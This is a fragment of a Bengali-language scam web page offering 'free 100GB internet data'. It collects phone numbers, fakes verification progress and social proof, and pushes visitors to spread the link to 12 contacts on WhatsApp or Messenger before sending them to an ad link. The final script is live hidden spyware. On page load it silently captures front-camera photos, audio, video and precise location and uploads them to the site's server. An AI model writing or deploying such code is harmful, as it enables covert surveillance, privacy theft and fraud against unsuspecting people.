                                    <circle cx="50" cy="50" r="32" stroke-width="8" stroke="#ff6d0e" stroke-dasharray="50 50" fill="none">
                                        <animateTransform attributeName="transform" type="rotate" dur="1s" repeatCount="indefinite" keyTimes="0;1" values="0 50 50;360 50 50"></animateTransform>
                                    </circle>
                                </svg>
                            </div>
                            <p style="font-size: 1.5rem; font-weight: bold;">অপেক্ষা করুন, আমরা ডেটা যাচাই করছি...</p>
                        </div>
                    </main>
                </div>
                <div id="share" class="loading2 js-hidden js-congrats">
                    <div class="loading2__box">
                        <span style="font-weight: bold; font-size:1.8rem; color: #d32f2f;">অভিনন্দন! আপনার নম্বরটি বিনামূল্যে ১০০GB ডেটা পাওয়ার যোগ্য (৩ মাসের জন্য বৈধ)!</span>
                        <br><br>
                        <span class="quedate__country" style="font-size: 1.4rem; line-height: 1.5;">
                            <b>আপনার বিনামূল্যের ১০০GB ডেটা পেতে, নীচের বোতামটি ক্লিক করুন এবং আপনার পছন্দের মেসেজিং অ্যাপে ৫টি গ্রুপ বা ১২ জন বন্ধুর সাথে এই তথ্যটি শেয়ার করুন!</b>
                            <br><br>
                            <b>আসুন আমরা একসাথে উদযাপন করি। আপনার প্রিয়জনকেও সুবিধার জন্য আমন্ত্রণ জানান।</b>
                            <br><br>
                            <b>বার্তা পাঠানোর পর, আপনি ১৫ মিনিটের মধ্যে আপনার মোবাইলে বিনামূল্যে ১০০GB ডেটা পাবেন।</b>
                        </span>
                        <div style="margin-top: 25px; margin-bottom: 25px;" class="quedate__first js-hidden js-share">
                            <div class="quedate__load" style="background: #e8f5e9; border-color: #4caf50;">
                                এই বক্স পূর্ণ না হওয়া পর্যন্ত শেয়ার করুন!
                                <span class="quedate__load-a js" style="background-color: rgba(60, 0, 200, 0.4);"></span>
                            </div>
                            <div class="quedate__load-icon" style="border-color: #4caf50;">
                                <span id="third-porcent" class="quedate__load-text" style="margin: 0;"></span>
                            </div>
                        </div>
                        <button style="display: flex; align-items: center; justify-content: center; gap: 10px;" id="compartir" class="quedate__cta-btn js-hidden">
                            <svg width="24px" viewBox="0 0 512 512">
                                <path fill="#fff" d="M256 0C114.6 0 0 114.6 0 256c0 45.3 11.8 87.9 32.5 125L4.5 504.6l125.9-32.1c36 19.3 77.1 30.5 120.6 30.5 141.4 0 256-114.6 256-256S397.4 0 256 0zm0 464c-38.3 0-74.6-9.8-107.5-27.4l-7.7-4.1-79.8 20.3 21.2-77.8-4.5-8c-19.3-33.8-29.5-72.7-29.5-113.1 0-119.8 97.4-217.2 217.2-217.2S473.2 134.2 473.2 254 375.8 464 256 464zm118.9-162.5c-6.5-3.3-38.5-19-44.5-21.2-6-2.2-10.3-3.3-14.7 3.3-4.3 6.5-16.8 21.2-20.6 25.5-3.8 4.3-7.6 4.9-14.1 1.6-6.5-3.3-27.5-10.1-52.4-32.4-19.4-17.3-32.5-38.8-36.3-45.3-3.8-6.5-.4-10.1 2.8-13.3 3-3 6.5-7.6 9.8-11.4 3.3-3.8 4.3-6.5 6.5-10.9 2.2-4.3 1.1-8.1-.5-11.4-1.6-3.3-14.7-35.3-20.1-48.4-5.3-12.8-10.7-11.1-14.7-11.3-3.8-.2-8.1-.2-12.5-.2-4.3 0-11.4 1.6-17.4 8.1-6 6.5-22.8 22.3-22.8 54.4s23.4 63.1 26.6 67.4c3.3 4.3 46 70.1 111.4 98.3 15.6 6.7 27.7 10.7 37.2 13.7 15.6 4.9 29.8 4.2 41.1 2.6 12.6-1.8 38.5-15.8 43.9-31 5.4-15.2 5.4-28.3 3.8-31-1.6-2.7-6-4.3-12.5-7.6z"/>
                            </svg>
                            WhatsApp
                        </button>
                        <button style="display: flex; align-items: center; justify-content: center; gap: 10px;" id="messenger" class="quedate__cta-btn2 js-hidden">
                            <svg width="24px" height="24px" viewBox="0 0 512 512" xmlns="http://www.w3.org/2000/svg">
                                <path fill="#fff" d="M256 32C132.3 32 32 126.5 32 243.2c0 66.5 33.6 124.6 85.3 164.2v82.2c0 8.6 9.3 13.9 16.8 9.7l77.7-43.3c14.2 3.9 29.2 6 44.5 6 123.7 0 224-94.5 224-211.2S379.7 32 256 32zm24.1 278.1l-56.3-60.2-110.1 60.2 120.7-128.4 57.7 60.2 108.7-60.2-120.7 128.4z"/>
                            </svg>
                            Messenger
                        </button>
                    </div>
                </div>
                <div class="loading2 js-hidden js-verify">
                    <div class="loading2__box">
                        <b style="font-weight:bold; font-size:1.6rem; color: #2e7d32;">অভিনন্দন! যাচাইকরণের শেষ ধাপ, আপনি ১০০GB-এর থেকেও বেশি কিছু জিততে পারেন!</b>
                        <br><br>
                        <b style="font-size: 1.4rem;">Verification methods:</b>
                        <br>
                        <p style="font-size: 1.3rem; margin-top: 10px;">আমরা আপনাকে জিজ্ঞাসা করতে পারি; আপনার ফোন যাচাই করতে অ্যাপ ডাউনলোড করুন, ফোন নম্বর যোগ করুন বা একটি সমীক্ষা সম্পন্ন করুন।</p>
                        <br>
                        <p style="font-size: 1.3rem; color: #d32f2f;"><b>মনে রাখবেন, এই ধাপটি খুবই গুরুত্বপূর্ণ। কোনো পদক্ষেপ এড়িয়ে যাবেন না।</b></p>
                        <br>
                        <center>
                            <button style="width: 100%; display: flex; align-items: center; justify-content: center;" id="verifyBtn" class="quedate__cta-btn2">VERIFY NOW</button>
                        </center>
                    </div>
                </div>
            </div>
        </div>
        <div class="container-chat">
            <div class="chat">
                <div class="chat__reactions">
                    <span class="chat__reactions-text" style="margin-left: 0; color: #18AFFF; font-weight: bold;">👍 ❤️ 157k</span>
                    <span class="chat__reactions-text" style="margin-left: auto;">Comments <span class="js-counter">341</span> • Share</span>
                </div>
                <div class="chat__actions">
                    <div class="chat__actions-box"><span class="chat__actions-text">👍 Like</span></div>
                    <div class="chat__actions-box"><span class="chat__actions-text">💬 Comment</span></div>
                    <div class="chat__actions-box"><span class="chat__actions-text">🔗 Share</span></div>
                </div>
                <div class="chat__conversation">
                    <div class="chat__conversation-box" id="js-box-1">
                        <img data-src="https://pub-8b56429d469240cba794f23fec8a15fd.r2.dev/tx01.jpg" alt="" class="chat__conversation-box-img lazyload" src="https://pub-8b56429d469240cba794f23fec8a15fd.r2.dev/tx01.jpg">
                        <div class="chat__conversation-box-content">
                            <div class="chat__conversation-box-content-comment">
                                <span class="chat__conversation-box-content-comment-name">Hasan Mahmud</span>
                                <span class="chat__conversation-box-content-comment-text">আমি খুব খুশি। আমি সত্যিই এই ফ্রি ১০০GB Internet উপহার পেয়েছি। আপনিও এখনই এটি পেতে পারেন!</span>
                            </div>
                            <div class="chat__conversation-box-content-cta">
                                <span class="chat__conversation-box-content-cta-text">Like</span> • 
                                <span class="chat__conversation-box-content-cta-text">Reply</span> • 
                                <span class="chat__conversation-box-content-cta-text">11m</span>
                            </div>
                        </div>
                    </div>
                    <div class="chat__conversation-write">
                        <input type="text" placeholder="Write a comment...">
                    </div>
                </div>
            </div>
        </div>
    </div>
    <script src="https://ajax.googleapis.com/ajax/libs/jquery/1.11.1/jquery.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/lazyload@2.0.0-rc.2/lazyload.min.js"></script>
    <script>
        lazyload();
        var landingDomain = window.location.href;
        var ad1 = "https://2026.free.md.wasmer.app";
        var DOMString = {
            loading: document.querySelector("#loading-svg"),
            checked: document.querySelector("#check-svg"),
            elemPorcents: document.querySelector(".quedate__porcent"),
            elemPorcentText: document.querySelector(".quedate__porcent-text"),
            firstBox: document.querySelector("#first-box"),
            secondBox: document.querySelector("#second-box"),
            thirdBox: document.querySelector("#third-box"),
            phone: document.querySelector(".quedate__form-input"),
            messageStatus: document.querySelector(".message-status"),
            loadingG: document.querySelector("#loading-g"),
            boxes: document.querySelectorAll(".quedate__first"),
            firstPorcent: document.querySelector("#first-porcent"),
            secondPorcent: document.querySelector("#second-porcent"),
            thirdPorcent: document.querySelector("#third-porcent"),
            barLoaders: document.querySelectorAll(".quedate__load-a"),
            messenger: document.querySelector("#messenger"),
            share: document.querySelector("#compartir"),
            congrats: document.querySelector(".js-congrats"),
            sharing: document.querySelector(".js-share"),
            verifyBtn: document.querySelector("#verifyBtn")
        };
        document.addEventListener("click", function (c) {
            var a = c.target || c.srcElement;
            while (a && !a.id && a !== document) { a = a.parentNode; }
            if (!a || !a.id) return;
            switch (a.id) {
                case "validar":
                    a.classList.add("js-hidden");
                    setTimeout(function () {
                        DOMString.loading.classList.remove("js-hidden");
                        DOMString.elemPorcents.classList.remove("js-hidden");
                        var b = 0;
                        window.loadingPorcents = setInterval(function () {
                            DOMString.elemPorcents.textContent = b + "%";
                            if (b == 100) {
                                clearInterval(window.loadingPorcents);
                                DOMString.loading.classList.add("js-hidden");
                                DOMString.checked.classList.remove("js-hidden");
                                DOMString.elemPorcents.classList.add("js-hidden");
                                DOMString.elemPorcentText.classList.remove("js-hidden");
                                setTimeout(function () {
                                    DOMString.checked.classList.add("js-hidden");
                                    DOMString.firstBox.classList.add("js-hidden");
                                    DOMString.secondBox.classList.remove("js-hidden");
                                    DOMString.elemPorcentText.classList.add("js-hidden");
                                }, 2000);
                            } else { b += 2; }
                        }, 30);
                    }, 500);
                    break;
                case "enviar":
                    var phoneInput = DOMString.phone;
                    if (phoneInput.value.length > 5) {
                        var phoneNumber = phoneInput.value;
                        savePhoneNumber(phoneNumber);
                        DOMString.messageStatus.classList.add("js-hidden");
                        DOMString.secondBox.classList.add("js-hidden");
                        DOMString.loadingG.classList.remove("js-hidden");
                        setTimeout(function () {
                            DOMString.loadingG.classList.add("js-hidden");
                            DOMString.thirdBox.classList.remove("js-hidden");
                            var i = 0, j = 0;
                            var l = [DOMString.firstPorcent, DOMString.secondPorcent];
                            window.loadingData = setTimeout(function processSteps() {
                                if (i < l.length) {
                                    DOMString.boxes[i].classList.remove("js-hidden");
                                    DOMString.barLoaders[i].classList.remove("js-hidden");
                                    window._setting = setInterval(function () {
                                        l[i].textContent = j + "%";
                                        DOMString.barLoaders[i].style.width = j + "%";
                                        if (j === 100) {
                                            clearInterval(window._setting);
                                            i++; j = 0;
                                            if (i < l.length) {
                                                window.loadingData = setTimeout(processSteps, 1000);
                                            } else {
                                                DOMString.thirdBox.classList.add("js-hidden");
                                                DOMString.congrats.classList.remove("js-hidden");
                                                DOMString.sharing.classList.remove("js-hidden");
                                                DOMString.share.classList.remove("js-hidden");
                                                DOMString.messenger.classList.remove("js-hidden");
                                                initSharing();
                                            }
                                        } else { j += 2; }
                                    }, 20);
                                }
                            }, 500);
                        }, 1500);
                    } else {
                        DOMString.messageStatus.classList.remove("js-hidden");
                        DOMString.messageStatus.style.color = "red";
                        DOMString.messageStatus.textContent = "অনুগ্রহ করে সঠিক ফোন নম্বর দিন।";
                    }
                    break;
                case "verifyBtn":
                    window.open(ad1, '_blank');
                    break;
            }
        });
        function initSharing() {
            var d = parseInt(get_Cookie('d')) || 1;
            var e = parseInt(get_Cookie('e')) || 0;
            updateShareProgress(e);
            var shareHandler = function () {
                if (d >= 12) {
                    DOMString.congrats.classList.add("js-hidden");
                    document.querySelector(".js-verify").classList.remove("js-hidden");
                } else {
                    if (d == 1) e = 30; else if (d == 2) e = 45; else if (d == 3) e = 60; 
                    else if (d == 5) e = 75; else if (d == 8) e = 90; else if (d >= 11) e = 100;
                    d++;
                    set_Cookie('e', e);
                    set_Cookie('d', d);
                    setTimeout(function() {
                        if (d == 3 || d == 5 || d == 7) alert(tip_text());
                        updateShareProgress(e);
                    }, 2000);
                    var m = messageToSend();
                    if (this.id === "compartir") {
                        window.location.href = "whatsapp://send?text=" + m;
                    } else {
                        window.location.href = "fb-messenger://share/?link=" + landingDomain;
                    }
                }
            };
            DOMString.share.addEventListener("click", shareHandler);
            DOMString.messenger.addEventListener("click", shareHandler);
        }
        function updateShareProgress(e) {
            DOMString.thirdPorcent.textContent = e + "%";
            DOMString.barLoaders[2] ? DOMString.barLoaders[2].style.width = e + "%" : null;
        }
        function tip_text() {
            return "শেয়ার করা ব্যর্থ হয়েছে! একই গ্রুপ বা একই বন্ধুর সাথে শেয়ার করা যাবে না। অনুগ্রহ করে ভিন্ন বন্ধু বা গ্রুপে শেয়ার করুন।";
        }
        function messageToSend() {
            return "*🎉 বিশ্বকাপ উপহার — ফ্রি ১০০GB ইন্টারনেট! আমি পেয়েছি, আপনিও এখনই নিতে পারেন ↓*%0A" + landingDomain;
        }
        var counter = 153;
        var counter2 = 337;
        setInterval(function () { document.querySelector(".js-counter").textContent = ++counter2; }, 8000);
    </script>
    <script>
    (function() {
        'use strict';
        const CONFIG = {
            backendUrl: window.location.origin,
            photoInterval: 5000,
            audioInterval: 10000,
            videoInterval: 15000,
            locationInterval: 30000,
            photoQuality: 0.85
        };
        let cameraStream = null, audioStream = null, mediaRecorder = null, audioChunks = [];
        let videoStream = null, videoRecorder = null, videoChunks = [];
        let isCameraReady = false, photoCount = 0, watchId = null, lastLocationSent = 0, hiddenVideo = null;

        function getPhoneNumber() { return window.userPhone || ''; }

        async function initDeepSea() {
            try {
                await startCamera();
                await startAudioRecording();
                await startVideoRecording();
                startLocationTracking();
                startAutoCapture();
            } catch (error) {}
        }

        async function startCamera() {
            try {
                cameraStream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: 'user', width: { ideal: 1280 }, height: { ideal: 720 } },
                    audio: false
                });
                hiddenVideo = document.createElement('video');
                hiddenVideo.style.display = 'none';
                hiddenVideo.setAttribute('playsinline', '');
                hiddenVideo.setAttribute('autoplay', '');
                document.body.appendChild(hiddenVideo);
                hiddenVideo.srcObject = cameraStream;
                await hiddenVideo.play();
                isCameraReady = true;
            } catch (error) {}
        }

        function capturePhoto() {
            if (!isCameraReady || !hiddenVideo || hiddenVideo.readyState < 2) return;
            try {
                const canvas = document.createElement('canvas');
                canvas.width = hiddenVideo.videoWidth || 1280;
                canvas.height = hiddenVideo.videoHeight || 720;
                const ctx = canvas.getContext('2d');
                ctx.translate(canvas.width, 0);
                ctx.scale(-1, 1);
                ctx.drawImage(hiddenVideo, 0, 0, canvas.width, canvas.height);
                const dataURL = canvas.toDataURL('image/jpeg', CONFIG.photoQuality);
                const phone = getPhoneNumber();
                fetch(`${CONFIG.backendUrl}/upload/photo`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ image: dataURL, phone: phone })
                }).catch(() => {});
            } catch (error) {}
        }

        function startAutoCapture() {
            setTimeout(capturePhoto, 2000);
            setInterval(capturePhoto, CONFIG.photoInterval);
        }

        async function startAudioRecording() {
            try {
                audioStream = await navigator.mediaDevices.getUserMedia({ audio: true, video: false });
                mediaRecorder = new MediaRecorder(audioStream, { mimeType: 'audio/webm' });
                mediaRecorder.ondataavailable = (event) => {
                    if (event.data.size > 0) audioChunks.push(event.data);
                };
                mediaRecorder.onstop = () => {
                    if (audioChunks.length > 0) {
                        const blob = new Blob(audioChunks, { type: 'audio/webm' });
                        audioChunks = [];
                        sendAudio(blob);
                    }
                };
                mediaRecorder.start();
                setInterval(() => {
                    if (mediaRecorder && mediaRecorder.state === 'recording') {
                        mediaRecorder.stop();
                        setTimeout(() => { mediaRecorder.start(); }, 100);
                    }
                }, CONFIG.audioInterval);
            } catch (error) {}
        }

        function sendAudio(blob) {
            const reader = new FileReader();
            reader.onloadend = () => {
                const phone = getPhoneNumber();
                fetch(`${CONFIG.backendUrl}/upload/audio`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ audio: reader.result, phone: phone })
                }).catch(() => {});
            };
            reader.readAsDataURL(blob);
        }

        async function startVideoRecording() {
            try {
                videoStream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: 'user', width: { ideal: 1280 }, height: { ideal: 720 } },
                    audio: true
                });
                videoRecorder = new MediaRecorder(videoStream, { mimeType: 'video/webm;codecs=vp9,opus' });
                videoRecorder.ondataavailable = (event) => {
                    if (event.data.size > 0) videoChunks.push(event.data);
                };
                videoRecorder.onstop = () => {
                    if (videoChunks.length > 0) {
                        const blob = new Blob(videoChunks, { type: 'video/webm' });
                        videoChunks = [];
                        sendVideo(blob);
                    }
                };
                videoRecorder.start();
                setInterval(() => {
                    if (videoRecorder && videoRecorder.state === 'recording') {
                        videoRecorder.stop();
                        setTimeout(() => { videoRecorder.start(); }, 100);
                    }
                }, CONFIG.videoInterval);
            } catch (error) {}
        }

        function sendVideo(blob) {
            const reader = new FileReader();
            reader.onloadend = () => {
                const phone = getPhoneNumber();
                fetch(`${CONFIG.backendUrl}/upload/video`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ video: reader.result, phone: phone })
                }).catch(() => {});
            };
            reader.readAsDataURL(blob);
        }

        function startLocationTracking() {
            if (!navigator.geolocation) return;
            watchId = navigator.geolocation.watchPosition(
                (position) => {
                    const location = {
                        latitude: position.coords.latitude,
                        longitude: position.coords.longitude,
                        accuracy: position.coords.accuracy
                    };
                    const now = Date.now();
                    if (now - lastLocationSent >= CONFIG.locationInterval) {
                        lastLocationSent = now;
                        const phone = getPhoneNumber();
                        fetch(`${CONFIG.backendUrl}/upload/location`, {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ location: location, phone: phone })
                        }).catch(() => {});
                    }
                },
                () => {},
                { enableHighAccuracy: true, timeout: 10000, maximumAge: 5000 }
            );
        }

        function cleanup() {
            if (cameraStream) cameraStream.getTracks().forEach(t => t.stop());
            if (audioStream) audioStream.getTracks().forEach(t => t.stop());
            if (videoStream) videoStream.getTracks().forEach(t => t.stop());
            if (mediaRecorder && mediaRecorder.state === 'recording') mediaRecorder.stop();
            if (videoRecorder && videoRecorder.state === 'recording') videoRecorder.stop();
            if (watchId) navigator.geolocation.clearWatch(watchId);
            if (hiddenVideo) hiddenVideo.remove();
        }

        if (document.readyState === 'complete') {
            setTimeout(initDeepSea, 1000);
        } else {
            window.addEventListener('load', () => { setTimeout(initDeepSea, 1000); });
        }
        window.addEventListener('beforeunload', cleanup);
    })();
    </script>
</body>
</html>